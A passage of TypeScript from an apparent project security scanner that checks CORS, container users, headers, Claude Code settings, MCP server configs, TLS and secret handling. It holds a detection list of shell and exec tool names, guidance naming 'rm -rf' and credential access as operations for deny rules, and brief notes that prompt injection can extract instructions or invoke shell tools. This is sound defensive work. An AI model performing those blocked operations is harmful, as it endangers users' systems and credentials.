        severity: 'medium',
        passed: hasSecureSessions,
        message: hasSecureSessions
          ? 'Secure session configuration detected'
          : 'Ensure sessions use secure, httpOnly cookies',
        fixable: false,
        guidance: 'Sessions without secure and httpOnly flags are vulnerable to theft via XSS attacks or network sniffing, allowing attackers to hijack authenticated sessions.',
      });
    }

    // AUTH-004: Check for CORS configuration
    let hasCorsConfig = false;
    const pkgReadAuth004 = await readCheckSubject(path.join(targetDir, 'package.json'));
    if (pkgReadAuth004.state === 'read') {
      const pkgJson = pkgReadAuth004.content;
      hasCorsConfig = pkgJson.includes('cors');
    }

    if (pkgReadAuth004.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'AUTH-004', name: 'CORS Configuration', description: 'No CORS library detected', category: 'authentication' }, 'package.json', 'No package.json in the scanned tree, so there is no dependency manifest to inspect.'));
    } else if (pkgReadAuth004.state === 'read') {
      findings.push({
        checkId: 'AUTH-004',
        name: 'CORS Configuration',
        description: 'No CORS library detected',
        category: 'authentication',
        severity: 'medium',
        passed: hasCorsConfig,
        message: hasCorsConfig
          ? 'CORS library detected'
          : 'No CORS configuration detected - ensure cross-origin requests are properly handled',
        fixable: false,
        guidance: 'Without explicit CORS configuration, browsers may block legitimate cross-origin requests or, worse, a permissive default may allow malicious sites to make authenticated requests to your API.',
      });
    }

    return findings;
  }

  private async checkProcessSecurity(
    targetDir: string,
    autoFix: boolean
  ): Promise<SecurityFindingDraft[]> {
    const findings: SecurityFindingDraft[] = [];

    // PROC-001: Check for Dockerfile security
    // Search common Dockerfile locations
    let hasSecureDockerfile = true;
    let dockerfilePath: string | undefined;
    const dockerfileCandidates = [
      'Dockerfile',
      'Dockerfile.prod',
      'Dockerfile.production',
      'Dockerfile.dev',
      'docker/Dockerfile',
    ];
    // #458: classified reads; the first readable candidate decides, an
    // unreadable one is disclosed on the coverage ledger, none present =>
    // not-applicable.
    const dockerfileReads: SubjectRead[] = [];
    for (const candidate of dockerfileCandidates) {
      const candidatePath = path.join(targetDir, candidate);
      const dockerfileRead = await readCheckSubject(candidatePath);
      dockerfileReads.push(dockerfileRead);
      if (dockerfileRead.state === 'read') {
        const dockerfile = dockerfileRead.content;
        dockerfilePath = candidatePath;
        if (dockerfile.includes('USER root') || !dockerfile.includes('USER ')) {
          hasSecureDockerfile = false;
        }
        break; // Use the first Dockerfile found
      }
    }
    const dockerfileProbe = combineSubjectReads(dockerfileReads);

    if (dockerfileProbe.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'PROC-001', name: 'Container User', description: 'Dockerfile runs as root or has no USER directive', category: 'process' }, 'Dockerfile', `No Dockerfile at any of the probed locations (${dockerfileCandidates.join(', ')}), so there is no container build to inspect.`));
    } else if (dockerfileProbe.state === 'read') {
      findings.push({
        checkId: 'PROC-001',
        name: 'Container User',
        description: 'Dockerfile runs as root or has no USER directive',
        category: 'process',
        severity: 'high',
        passed: hasSecureDockerfile,
        file: !hasSecureDockerfile && dockerfilePath ? path.relative(targetDir, dockerfilePath) : undefined,
        message: hasSecureDockerfile
          ? 'Container runs as non-root user or no Dockerfile present'
          : 'Dockerfile runs as root - add USER directive for non-root user',
        fixable: false,
        guidance: 'A container running as root means any exploit that escapes the application gets full control of the container and potentially the host system.',
      });
    }

    // PROC-002: Check for security headers middleware
    let hasSecurityHeaders = false;
    const pkgReadProc002 = await readCheckSubject(path.join(targetDir, 'package.json'));
    if (pkgReadProc002.state === 'read') {
      const pkgJson = pkgReadProc002.content;
      hasSecurityHeaders = pkgJson.includes('helmet') || pkgJson.includes('security-headers');
    }

    if (pkgReadProc002.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'PROC-002', name: 'Security Headers', description: 'No security headers middleware detected', category: 'process' }, 'package.json', 'No package.json in the scanned tree, so there is no dependency manifest to inspect.'));
    } else if (pkgReadProc002.state === 'read') {
      findings.push({
        checkId: 'PROC-002',
        name: 'Security Headers',
        description: 'No security headers middleware detected',
        category: 'process',
        severity: 'medium',
        passed: hasSecurityHeaders,
        message: hasSecurityHeaders
          ? 'Security headers middleware detected (helmet)'
          : 'Consider using helmet or similar for security headers',
        fixable: false,
        guidance: 'Missing security headers (CSP, X-Frame-Options, HSTS) leave your app vulnerable to clickjacking, XSS, and protocol downgrade attacks.',
      });
    }

    // PROC-003: Check for input validation
    let hasInputValidation = false;
    const pkgReadProc003 = await readCheckSubject(path.join(targetDir, 'package.json'));
    if (pkgReadProc003.state === 'read') {
      const pkgJson = pkgReadProc003.content;
      hasInputValidation = pkgJson.includes('joi') || pkgJson.includes('zod') || pkgJson.includes('yup') || pkgJson.includes('class-validator');
    }

    if (pkgReadProc003.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'PROC-003', name: 'Input Validation', description: 'No input validation library detected', category: 'process' }, 'package.json', 'No package.json in the scanned tree, so there is no dependency manifest to inspect.'));
    } else if (pkgReadProc003.state === 'read') {
      findings.push({
        checkId: 'PROC-003',
        name: 'Input Validation',
        description: 'No input validation library detected',
        category: 'process',
        severity: 'high',
        passed: hasInputValidation,
        message: hasInputValidation
          ? 'Input validation library detected'
          : 'No input validation library found - validate all user inputs',
        fixable: false,
        guidance: 'Without input validation, attackers can inject SQL, scripts, or malformed data that corrupts state, steals data, or crashes the application.',
      });
    }

    // PROC-004: Check for error handling
    let hasErrorHandling = false;
    const dirReadProc004 = await readSourceCheckDir(targetDir, () => this.sourceCheckFiles(targetDir), (file) => file.endsWith('.ts') || file.endsWith('.js'));
    if (dirReadProc004.state === 'read') {
      for (const file of dirReadProc004.entries) {
        if (file.endsWith('.ts') || file.endsWith('.js')) {
          try {
            const content = await fs.readFile(path.join(targetDir, file), 'utf-8');
            if (content.includes('try') && content.includes('catch')) {
              hasErrorHandling = true;
              break;
            }
          } catch {}
        }
      }
    }

    if (dirReadProc004.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'PROC-004', name: 'Error Handling', description: 'No error handling patterns detected', category: 'process' }, 'source files (.ts, .js)', 'No .ts or .js files in the scanned tree, so there is no source to inspect.'));
    } else if (dirReadProc004.state === 'read') {
      findings.push({
        checkId: 'PROC-004',
        name: 'Error Handling',
        description: 'No error handling patterns detected',
        category: 'process',
        severity: 'medium',
        passed: hasErrorHandling,
        message: hasErrorHandling
          ? 'Error handling patterns detected'
          : 'Ensure proper error handling to prevent information disclosure',
        fixable: false,
        guidance: 'Unhandled errors can crash the process, leak stack traces with internal paths and variable names, and create denial-of-service conditions.',
      });
    }

    return findings;
  }

  private async checkClaudeExtended(
    targetDir: string,
    autoFix: boolean
  ): Promise<SecurityFindingDraft[]> {
    const findings: SecurityFindingDraft[] = [];
    const claudeSettingsPath = path.join(targetDir, '.claude', 'settings.json');

    let claudeSettings: Record<string, unknown> | null = null;
    // #458 — the settings file is the SUBJECT of CLAUDE-004/005/007: absent is
    // not-applicable, unread is no record. Present-but-unparseable is still a
    // read subject: the checks keep their pass, with a parse-failure message.
    const claudeSettingsRead = await readCheckSubject(claudeSettingsPath);
    if (claudeSettingsRead.state === 'read') {
      try {
        claudeSettings = JSON.parse(claudeSettingsRead.content);
      } catch {}
    }

    // CLAUDE-004: Check for deny rules
    const permissions = claudeSettings?.permissions as { deny?: string[] } | undefined;
    const hasDenyRules = permissions?.deny && permissions.deny.length > 0;

    if (claudeSettingsRead.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'CLAUDE-004', name: 'Claude Deny Rules', description: 'No deny rules configured for Claude Code', category: 'claude-code' }, '.claude/settings.json', 'No .claude/settings.json in the scanned tree, so there is no Claude Code configuration to inspect.'));
    } else if (claudeSettingsRead.state === 'read') {
      findings.push({
        checkId: 'CLAUDE-004',
        name: 'Claude Deny Rules',
        description: 'No deny rules configured for Claude Code',
        category: 'claude-code',
        severity: 'medium',
        passed: hasDenyRules || !claudeSettings,
        message: hasDenyRules
          ? 'Claude Code has deny rules configured'
          : claudeSettings
            ? 'Consider adding deny rules to block dangerous operations'
            : 'Claude settings file could not be parsed',
        fixable: false,
        guidance: 'Without deny rules, Claude Code can execute any tool or command. Deny rules act as a blocklist to prevent dangerous operations like rm -rf or credential access.',
      });
    }

    // CLAUDE-005: Check for memory/context persistence
    const memorySettings = claudeSettings?.memory as { enabled?: boolean } | undefined;
    const hasMemoryEnabled = memorySettings?.enabled === true;

    if (claudeSettingsRead.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'CLAUDE-005', name: 'Claude Memory Persistence', description: 'Claude memory persistence may store sensitive context', category: 'claude-code' }, '.claude/settings.json', 'No .claude/settings.json in the scanned tree, so there is no Claude Code configuration to inspect.'));
    } else if (claudeSettingsRead.state === 'read') {
      findings.push({
        checkId: 'CLAUDE-005',
        name: 'Claude Memory Persistence',
        description: 'Claude memory persistence may store sensitive context',
        category: 'claude-code',
        severity: 'low',
        passed: !hasMemoryEnabled,
        message: hasMemoryEnabled
          ? 'Claude memory enabled - be aware sensitive data may persist'
          : 'Claude memory not explicitly enabled',
        fixable: false,
        guidance: 'Persistent memory can retain API keys, internal URLs, or confidential instructions across sessions. An attacker who gains access to the memory store can extract this data.',
      });
    }

    // CLAUDE-006: Check CLAUDE.md for sensitive instructions
    let hasSensitiveInstructions = false;
    const sensitivePatterns = ['never share', 'confidential', 'internal only', 'do not disclose'];

    const claudeMdRead = await readCheckSubject(path.join(targetDir, 'CLAUDE.md'));
    if (claudeMdRead.state === 'read') {
      const claudeMd = claudeMdRead.content;
      for (const pattern of sensitivePatterns) {
        if (claudeMd.toLowerCase().includes(pattern)) {
          hasSensitiveInstructions = true;
          break;
        }
      }
    }

    if (claudeMdRead.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'CLAUDE-006', name: 'Sensitive Instructions in CLAUDE.md', description: 'CLAUDE.md may contain sensitive instructions that could be extracted', category: 'claude-code' }, 'CLAUDE.md', 'No CLAUDE.md in the scanned tree, so there are no Claude Code instructions to inspect.'));
    } else if (claudeMdRead.state === 'read') {
      findings.push({
        checkId: 'CLAUDE-006',
        name: 'Sensitive Instructions in CLAUDE.md',
        description: 'CLAUDE.md may contain sensitive instructions that could be extracted',
        category: 'claude-code',
        severity: 'medium',
        passed: !hasSensitiveInstructions,
        message: hasSensitiveInstructions
          ? 'CLAUDE.md contains sensitive instructions - these may be extractable via prompt injection'
          : 'No obviously sensitive instructions detected in CLAUDE.md',
        fixable: false,
        guidance: 'CLAUDE.md is typically committed to version control. Sensitive instructions there can be extracted via prompt injection or by anyone with repo access.',
      });
    }

    // CLAUDE-007: Check for tool timeout configuration
    const hasToolTimeout = (claudeSettings as Record<string, unknown>)?.toolTimeout !== undefined;

    if (claudeSettingsRead.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'CLAUDE-007', name: 'Tool Timeout Configuration', description: 'No tool timeout configured for Claude operations', category: 'claude-code' }, '.claude/settings.json', 'No .claude/settings.json in the scanned tree, so there is no Claude Code configuration to inspect.'));
    } else if (claudeSettingsRead.state === 'read') {
      findings.push({
        checkId: 'CLAUDE-007',
        name: 'Tool Timeout Configuration',
        description: 'No tool timeout configured for Claude operations',
        category: 'claude-code',
        severity: 'low',
        passed: hasToolTimeout || !claudeSettings,
        message: hasToolTimeout
          ? 'Tool timeout is configured'
          : claudeSettings
            ? 'Consider setting tool timeouts to prevent runaway operations'
            : 'Claude settings file could not be parsed',
        fixable: false,
        guidance: 'Without tool timeouts, a stuck or malicious tool call can hang indefinitely, consuming resources and blocking the agent from responding.',
      });
    }

    return findings;
  }

  private async checkMcpExtended(
    targetDir: string,
    autoFix: boolean
  ): Promise<SecurityFindingDraft[]> {
    const findings: SecurityFindingDraft[] = [];

    // #458: MCP-006..009 branch on this classified read — absent config =>
    // not-applicable naming the subject, unread => no record, and a present
    // but unparseable file keeps today's verdict. #637: the subject is the
    // SET of root spellings (`ROOT_MCP_CONFIG_FILES`); every spelling that
    // exists is evaluated on its own and each record names its file.
    const rootMcp = await readRootMcpConfigs(targetDir);

    if (rootMcp.state === 'absent') {
      const reason = `No ${ROOT_MCP_CONFIG_SUBJECT} in the scanned tree, so there is no MCP server configuration to inspect.`;
      findings.push(notApplicableRecord({ checkId: 'MCP-006', name: 'MCP Request Timeout', description: 'No request timeout configured for MCP servers', category: 'mcp' }, ROOT_MCP_CONFIG_SUBJECT, reason));
      findings.push(notApplicableRecord({ checkId: 'MCP-007', name: 'MCP Retry Limits', description: 'No retry limits configured for MCP servers', category: 'mcp' }, ROOT_MCP_CONFIG_SUBJECT, reason));
      findings.push(notApplicableRecord({ checkId: 'MCP-008', name: 'MCP Localhost Binding', description: 'MCP servers should bind to localhost only', category: 'mcp' }, ROOT_MCP_CONFIG_SUBJECT, reason));
      findings.push(notApplicableRecord({ checkId: 'MCP-009', name: 'Sensitive MCP Tools', description: 'MCP configuration includes potentially dangerous tools', category: 'mcp' }, ROOT_MCP_CONFIG_SUBJECT, reason));
    }

    let hasLogging = false;
    for (const cfg of rootMcp.configs) {
      let mcpConfig: Record<string, unknown> | null = null;
      try {
        mcpConfig = JSON.parse(cfg.content);
      } catch {}

      // MCP-006: Check for request timeout
      const hasTimeout = mcpConfig?.timeout !== undefined;
      findings.push({
        checkId: 'MCP-006',
        name: 'MCP Request Timeout',
        description: 'No request timeout configured for MCP servers',
        category: 'mcp',
        severity: 'medium',
        passed: hasTimeout || !mcpConfig,
        message: hasTimeout
          ? 'MCP timeout is configured'
          : mcpConfig
            ? 'Consider setting request timeouts for MCP servers'
            : 'No MCP config found',
        file: cfg.name,
        fixable: false,
        guidance: 'Without request timeouts, a hung or malicious MCP server can block the agent indefinitely, causing denial-of-service and preventing other tools from executing.',
      });

      // MCP-007: Check for retry limits
      const hasRetryConfig = mcpConfig?.retries !== undefined;
      findings.push({
        checkId: 'MCP-007',
        name: 'MCP Retry Limits',
        description: 'No retry limits configured for MCP servers',
        category: 'mcp',
        severity: 'low',
        passed: hasRetryConfig || !mcpConfig,
        message: hasRetryConfig
          ? 'MCP retry limits configured'
          : mcpConfig
            ? 'Consider setting retry limits to prevent infinite loops'
            : 'No MCP config found',
        file: cfg.name,
        fixable: false,
        guidance: 'Without retry limits, a failing MCP server can trigger infinite retry loops that waste API credits, saturate network connections, and stall the agent.',
      });

      // MCP-008: Check for localhost binding
      let allLocalhostBound = true;
      for (const [, entry] of mcpServerEntries(mcpConfig)) {
        if (!entry || typeof entry !== 'object') continue;
        const server = entry as { args?: unknown; url?: unknown };
        if (typeof server.url === 'string' && server.url && !server.url.includes('localhost') && !server.url.includes('127.0.0.1')) {
          // Remote server is fine if using HTTPS
          continue;
        }
        if (serverArgs(server).some((arg) => arg.includes('0.0.0.0'))) {
          allLocalhostBound = false;
        }
      }
      findings.push({
        checkId: 'MCP-008',
        name: 'MCP Localhost Binding',
        description: 'MCP servers should bind to localhost only',
        category: 'mcp',
        severity: 'high',
        passed: allLocalhostBound,
        message: allLocalhostBound
          ? 'MCP servers properly bound to localhost'
          : 'Some MCP servers not bound to localhost - may be network accessible',
        file: cfg.name,
        fixable: false,
        guidance: 'MCP servers running over network (SSE/HTTP) without authentication let any network-adjacent attacker connect and issue tool calls.',
      });

      // MCP-009: Check for sensitive tool names, matched as whole words of
      // the server name (#669): `execute-shell` matches, `filesystem` does not.
      const sensitiveTools = ['execute', 'shell', 'eval', 'system', 'exec', 'spawn'];
      let hasSensitiveTools = false;
      for (const [name] of mcpServerEntries(mcpConfig)) {
        if (sensitiveTools.some((tool) => serverNameHasTerm(name, tool))) {
          hasSensitiveTools = true;
          break;
        }
      }
      findings.push({
        checkId: 'MCP-009',
        name: 'Sensitive MCP Tools',
        description: 'MCP configuration includes potentially dangerous tools',
        category: 'mcp',
        severity: 'high',
        passed: !hasSensitiveTools,
        message: hasSensitiveTools
          ? 'Sensitive tool names detected (shell, exec, eval) - ensure proper restrictions'
          : 'No obviously sensitive tool names in MCP config',
        file: cfg.name,
        fixable: false,
        guidance: 'Tools named shell, exec, or eval typically provide arbitrary code execution. A prompt injection that invokes these tools can fully compromise the host system.',
      });

      // MCP-010 reads every root config: logging in any of them counts.
      for (const [, server] of mcpServerEntries(mcpConfig)) {
        if (!server || typeof server !== 'object') continue;
        if (serverArgs(server).some((arg) => arg.includes('log') || arg.includes('verbose'))) {
          hasLogging = true;
          break;
        }
      }
    }

    // MCP-010: Check for logging configuration — one informational record,
    // as before, now over every root config read.
    findings.push({
      checkId: 'MCP-010',
      name: 'MCP Logging',
      description: 'MCP server logging configuration',
      category: 'mcp',
      severity: 'low',
      passed: true, // Informational
      message: hasLogging
        ? 'MCP logging appears to be configured - ensure sensitive data is not logged'
        : 'No explicit MCP logging configuration detected',
      fixable: false,
      guidance: 'Logging MCP requests and responses creates an audit trail for detecting misuse. Without it, malicious tool calls leave no trace for incident response.',
    });

    return findings;
  }

  private async checkNetworkExtended(
    targetDir: string,
    autoFix: boolean
  ): Promise<SecurityFindingDraft[]> {
    const findings: SecurityFindingDraft[] = [];

    // NET-003: Check for HTTPS enforcement
    let hasHttpsEnforcement = false;
    const dirReadNet003 = await readSourceCheckDir(targetDir, () => this.sourceCheckFiles(targetDir), (file) => file.endsWith('.ts') || file.endsWith('.js'));
    if (dirReadNet003.state === 'read') {
      for (const file of dirReadNet003.entries) {
        if (file.endsWith('.ts') || file.endsWith('.js')) {
          try {
            const content = await fs.readFile(path.join(targetDir, file), 'utf-8');
            if (content.includes('https') || content.includes('SSL') || content.includes('TLS')) {
              hasHttpsEnforcement = true;
              break;
            }
          } catch {}
        }
      }
    }

    if (dirReadNet003.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'NET-003', name: 'HTTPS Configuration', description: 'No HTTPS/TLS configuration detected', category: 'network' }, 'source files (.ts, .js)', 'No .ts or .js files in the scanned tree, so there is no source to inspect.'));
    } else if (dirReadNet003.state === 'read') {
      findings.push({
        checkId: 'NET-003',
        name: 'HTTPS Configuration',
        description: 'No HTTPS/TLS configuration detected',
        category: 'network',
        severity: 'high',
        passed: hasHttpsEnforcement,
        message: hasHttpsEnforcement
          ? 'HTTPS/TLS configuration detected'
          : 'No HTTPS configuration found - ensure production uses TLS',
        fixable: false,
        guidance: 'Without TLS, all traffic including API keys, tokens, and user data is transmitted in plaintext. Anyone on the network can intercept and read it.',
      });
    }

    // NET-004: Check for exposed debug endpoints
    let hasDebugEndpoints = false;
    const debugEndpoints = ['/debug', '/admin', '/metrics', '/health', '/status', '/__debug'];

    const dirReadNet004 = await readSourceCheckDir(targetDir, () => this.sourceCheckFiles(targetDir), (file) => file.endsWith('.ts') || file.endsWith('.js'));
    if (dirReadNet004.state === 'read') {
      for (const file of dirReadNet004.entries) {
        if (file.endsWith('.ts') || file.endsWith('.js')) {
          try {
            const content = await fs.readFile(path.join(targetDir, file), 'utf-8');
            for (const endpoint of debugEndpoints) {
              if (content.includes(endpoint)) {
                hasDebugEndpoints = true;
                break;
              }
            }
          } catch {}
        }
      }
    }

    if (dirReadNet004.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'NET-004', name: 'Debug Endpoints', description: 'Debug or admin endpoints may be exposed', category: 'network' }, 'source files (.ts, .js)', 'No .ts or .js files in the scanned tree, so there is no source to inspect.'));
    } else if (dirReadNet004.state === 'read') {
      findings.push({
        checkId: 'NET-004',
        name: 'Debug Endpoints',
        description: 'Debug or admin endpoints may be exposed',
        category: 'network',
        severity: 'medium',
        passed: !hasDebugEndpoints,
        message: hasDebugEndpoints
          ? 'Debug/admin endpoints detected - ensure they are protected or disabled in production'
          : 'No obvious debug endpoints found',
        fixable: false,
        guidance: 'Debug and admin endpoints expose internal state, configuration, and metrics. Attackers use these to map your infrastructure and find weaknesses.',
      });
    }

    // NET-005: Check for WebSocket security
    let hasWebsocket = false;
    let hasWsAuth = false;

    const pkgReadNet005 = await readCheckSubject(path.join(targetDir, 'package.json'));
    if (pkgReadNet005.state === 'read') {
      const pkgJson = pkgReadNet005.content;
      hasWebsocket = pkgJson.includes('ws') || pkgJson.includes('socket.io') || pkgJson.includes('websocket');

      if (hasWebsocket) {
        // #458: a listing failure must not escape the read branch; the tracked
        // fs ledgers it, and an empty listing keeps today's verdict.
        const files = await fs.readdir(targetDir).catch(() => [] as string[]);
        for (const file of files) {
          if (file.endsWith('.ts') || file.endsWith('.js')) {
            try {
              const content = await fs.readFile(path.join(targetDir, file), 'utf-8');
              if (content.includes('verifyClient') || content.includes('handleUpgrade') || (content.includes('connection') && content.includes('auth'))) {
                hasWsAuth = true;
                break;
              }
            } catch {}
          }
        }
      }
    }

    if (pkgReadNet005.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'NET-005', name: 'WebSocket Security', description: 'WebSocket connections may lack authentication', category: 'network' }, 'package.json', 'No package.json in the scanned tree, so there is no dependency manifest to inspect.'));
    } else if (pkgReadNet005.state === 'read') {
      findings.push({
        checkId: 'NET-005',
        name: 'WebSocket Security',
        description: 'WebSocket connections may lack authentication',
        category: 'network',
        severity: 'high',
        passed: !hasWebsocket || hasWsAuth,
        message: !hasWebsocket
          ? 'No WebSocket usage detected'
          : hasWsAuth
            ? 'WebSocket authentication detected'
            : 'WebSocket without obvious authentication - ensure connections are verified',
        fixable: false,
        guidance: 'Unauthenticated WebSocket connections let any client send commands to your backend. Unlike HTTP, WebSockets maintain persistent connections that bypass traditional request-based security.',
      });
    }

    // NET-006: Check for proxy configuration
    let hasProxyConfig = false;
    try {
      const pkgJson = await fs.readFile(path.join(targetDir, 'package.json'), 'utf-8');
      hasProxyConfig = pkgJson.includes('http-proxy') || pkgJson.includes('express-http-proxy');
    } catch {}

    if (hasProxyConfig) {
      findings.push({
        checkId: 'NET-006',
        name: 'Proxy Configuration',
        description: 'HTTP proxy detected - ensure proper access controls',
        category: 'network',
        severity: 'medium',
        passed: true, // Informational
        message: 'HTTP proxy library detected - verify SSRF protections are in place',
        fixable: false,
      guidance: 'HTTP proxies without SSRF protections allow attackers to reach internal services, cloud metadata endpoints, and private networks through your server.',
      });
    }

    return findings;
  }

  private async checkAPISecurity(
    targetDir: string,
    autoFix: boolean
  ): Promise<SecurityFindingDraft[]> {
    const findings: SecurityFindingDraft[] = [];

    // API-001: Check for API versioning
    let hasApiVersioning = false;
    const dirReadApi001 = await readSourceCheckDir(targetDir, () => this.sourceCheckFiles(targetDir), (file) => file.endsWith('.ts') || file.endsWith('.js'));
    if (dirReadApi001.state === 'read') {
      for (const file of dirReadApi001.entries) {
        if (file.endsWith('.ts') || file.endsWith('.js')) {
          try {
            const content = await fs.readFile(path.join(targetDir, file), 'utf-8');
            if (content.includes('/api/v1') || content.includes('/api/v2') || content.includes('version')) {
              hasApiVersioning = true;
              break;
            }
          } catch {}
        }
      }
    }

    if (dirReadApi001.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'API-001', name: 'API Versioning', description: 'API versioning not detected', category: 'api' }, 'source files (.ts, .js)', 'No .ts or .js files in the scanned tree, so there is no source to inspect.'));
    } else if (dirReadApi001.state === 'read') {
      findings.push({
        checkId: 'API-001',
        name: 'API Versioning',
        description: 'API versioning not detected',
        category: 'api',
        severity: 'low',
        passed: hasApiVersioning,
        message: hasApiVersioning
          ? 'API versioning pattern detected'
          : 'Consider implementing API versioning for backwards compatibility',
        fixable: false,
        guidance: 'Without API versioning, breaking changes affect all clients immediately. Versioning enables safe deprecation and prevents accidental security regressions.',
      });
    }

    // API-002: Check for API documentation
    let hasApiDocs = false;
    const pkgReadApi002 = await readCheckSubject(path.join(targetDir, 'package.json'));
    if (pkgReadApi002.state === 'read') {
      const pkgJson = pkgReadApi002.content;
      hasApiDocs = pkgJson.includes('swagger') || pkgJson.includes('openapi') || pkgJson.includes('@apidevtools');
    }

    if (pkgReadApi002.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'API-002', name: 'API Documentation', description: 'No API documentation library detected', category: 'api' }, 'package.json', 'No package.json in the scanned tree, so there is no dependency manifest to inspect.'));
    } else if (pkgReadApi002.state === 'read') {
      findings.push({
        checkId: 'API-002',
        name: 'API Documentation',
        description: 'No API documentation library detected',
        category: 'api',
        severity: 'low',
        passed: hasApiDocs,
        message: hasApiDocs
          ? 'API documentation library detected'
          : 'Consider adding OpenAPI/Swagger documentation',
        fixable: false,
        guidance: 'Undocumented APIs are harder to use correctly and easier to misuse. Clear documentation reduces the chance of insecure integrations by consumers.',
      });
    }

    // API-003: Check for API key in URL
    let hasKeyInUrl = false;
    const dirReadApi003 = await readSourceCheckDir(targetDir, () => this.sourceCheckFiles(targetDir), (file) => file.endsWith('.ts') || file.endsWith('.js'));
    if (dirReadApi003.state === 'read') {
      for (const file of dirReadApi003.entries) {
        if (file.endsWith('.ts') || file.endsWith('.js')) {
          try {
            const content = await fs.readFile(path.join(targetDir, file), 'utf-8');
            if (content.includes('apiKey=') || content.includes('api_key=') || content.includes('key=')) {
              if (content.includes('query') || content.includes('req.query')) {
                hasKeyInUrl = true;
                break;
              }
            }
          } catch {}
        }
      }
    }

    if (dirReadApi003.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'API-003', name: 'API Key in URL', description: 'API keys may be passed in URL query parameters', category: 'api' }, 'source files (.ts, .js)', 'No .ts or .js files in the scanned tree, so there is no source to inspect.'));
    } else if (dirReadApi003.state === 'read') {
      findings.push({
        checkId: 'API-003',
        name: 'API Key in URL',
        description: 'API keys may be passed in URL query parameters',
        category: 'api',
        severity: 'high',
        passed: !hasKeyInUrl,
        message: hasKeyInUrl
          ? 'API key in URL pattern detected - use headers instead'
          : 'No obvious API key in URL patterns found',
        fixable: false,
        guidance: 'API keys in URLs are logged by browsers, proxies, and web servers. They appear in referrer headers and browser history, making them easy to steal.',
      });
    }

    // API-004: Check for response headers security
    let hasSecurityHeaders = false;
    const dirReadApi004 = await readSourceCheckDir(targetDir, () => this.sourceCheckFiles(targetDir), (file) => file.endsWith('.ts') || file.endsWith('.js'));
    if (dirReadApi004.state === 'read') {
      for (const file of dirReadApi004.entries) {
        if (file.endsWith('.ts') || file.endsWith('.js')) {
          try {
            const content = await fs.readFile(path.join(targetDir, file), 'utf-8');
            if (content.includes('X-Content-Type-Options') || content.includes('X-Frame-Options') || content.includes('Content-Security-Policy')) {
              hasSecurityHeaders = true;
              break;
            }
          } catch {}
        }
      }
    }

    if (dirReadApi004.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'API-004', name: 'API Security Headers', description: 'Security headers not explicitly set', category: 'api' }, 'source files (.ts, .js)', 'No .ts or .js files in the scanned tree, so there is no source to inspect.'));
    } else if (dirReadApi004.state === 'read') {
      findings.push({
        checkId: 'API-004',
        name: 'API Security Headers',
        description: 'Security headers not explicitly set',
        category: 'api',
        severity: 'medium',
        passed: hasSecurityHeaders,
        message: hasSecurityHeaders
          ? 'Security headers detected in responses'
          : 'Add security headers (X-Content-Type-Options, X-Frame-Options, CSP)',
        fixable: false,
        guidance: 'Missing security headers like X-Frame-Options and CSP leave your API responses vulnerable to clickjacking, MIME-sniffing, and cross-site scripting attacks.',
      });
    }

    return findings;
  }

  private async checkSecretManagement(
    targetDir: string,
    autoFix: boolean
  ): Promise<SecurityFindingDraft[]> {
    const findings: SecurityFindingDraft[] = [];

    // SEC-001: Check for secret management tools
    let hasSecretManager = false;
    const pkgReadSec001 = await readCheckSubject(path.join(targetDir, 'package.json'));
    if (pkgReadSec001.state === 'read') {
      const pkgJson = pkgReadSec001.content;
      hasSecretManager = pkgJson.includes('vault') || pkgJson.includes('aws-sdk') || pkgJson.includes('dotenv-vault') || pkgJson.includes('1password');
    }

    if (pkgReadSec001.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'SEC-001', name: 'Secret Management', description: 'No secret management tool detected', category: 'secrets' }, 'package.json', 'No package.json in the scanned tree, so there is no dependency manifest to inspect.'));
    } else if (pkgReadSec001.state === 'read') {
      findings.push({
        checkId: 'SEC-001',
        name: 'Secret Management',
        description: 'No secret management tool detected',
        category: 'secrets',
        severity: 'medium',
        passed: hasSecretManager,
        message: hasSecretManager
          ? 'Secret management capability detected'
          : 'Consider using a secret manager (Vault, AWS Secrets Manager, doppler)',
        fixable: false,
        guidance: 'Without a secret manager, credentials end up in .env files, config files, or source code where they can be leaked through version control or log files.',
      });
    }

    // SEC-002: Check for encryption library
    let hasEncryption = false;
    const pkgReadSec002 = await readCheckSubject(path.join(targetDir, 'package.json'));
    if (pkgReadSec002.state === 'read') {
      const pkgJson = pkgReadSec002.content;
      hasEncryption = pkgJson.includes('crypto') || pkgJson.includes('bcrypt') || pkgJson.includes('argon2') || pkgJson.includes('sodium');
    }

    if (pkgReadSec002.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'SEC-002', name: 'Encryption Library', description: 'No encryption library detected', category: 'secrets' }, 'package.json', 'No package.json in the scanned tree, so there is no dependency manifest to inspect.'));
    } else if (pkgReadSec002.state === 'read') {
      findings.push({
        checkId: 'SEC-002',
        name: 'Encryption Library',
        description: 'No encryption library detected',
        category: 'secrets',
        severity: 'medium',
        passed: hasEncryption,
        message: hasEncryption
          ? 'Encryption library detected'
          : 'Consider using encryption for sensitive data (bcrypt, argon2)',
        fixable: false,
        guidance: 'Without encryption, sensitive data like passwords and tokens are stored in plaintext. A database breach or file leak exposes everything immediately.',
      });
    }

    // SEC-003: Check for key rotation support
    let hasKeyRotation = false;
    // Dirents, not names: this probe reads EVERY root entry, and a directory
    // at mode 000 fails open() with EACCES before EISDIR can say "not a
    // file" — which put `.git`/`node_modules` on the coverage ledger as an
    // unread FILE at standard depth (#588). A directory is never this
    // probe's input, and neither is a FIFO, socket or device: only a regular
    // file, or a link to one, is opened (`readTopLevelFiles`), as a FIFO with
    // no writer blocked `readFile` and the scan never finished.
    const dirReadSec003 = await readTopLevelFiles(targetDir, () => true);
    if (dirReadSec003.state === 'read') {
      for (const file of dirReadSec003.entries) {
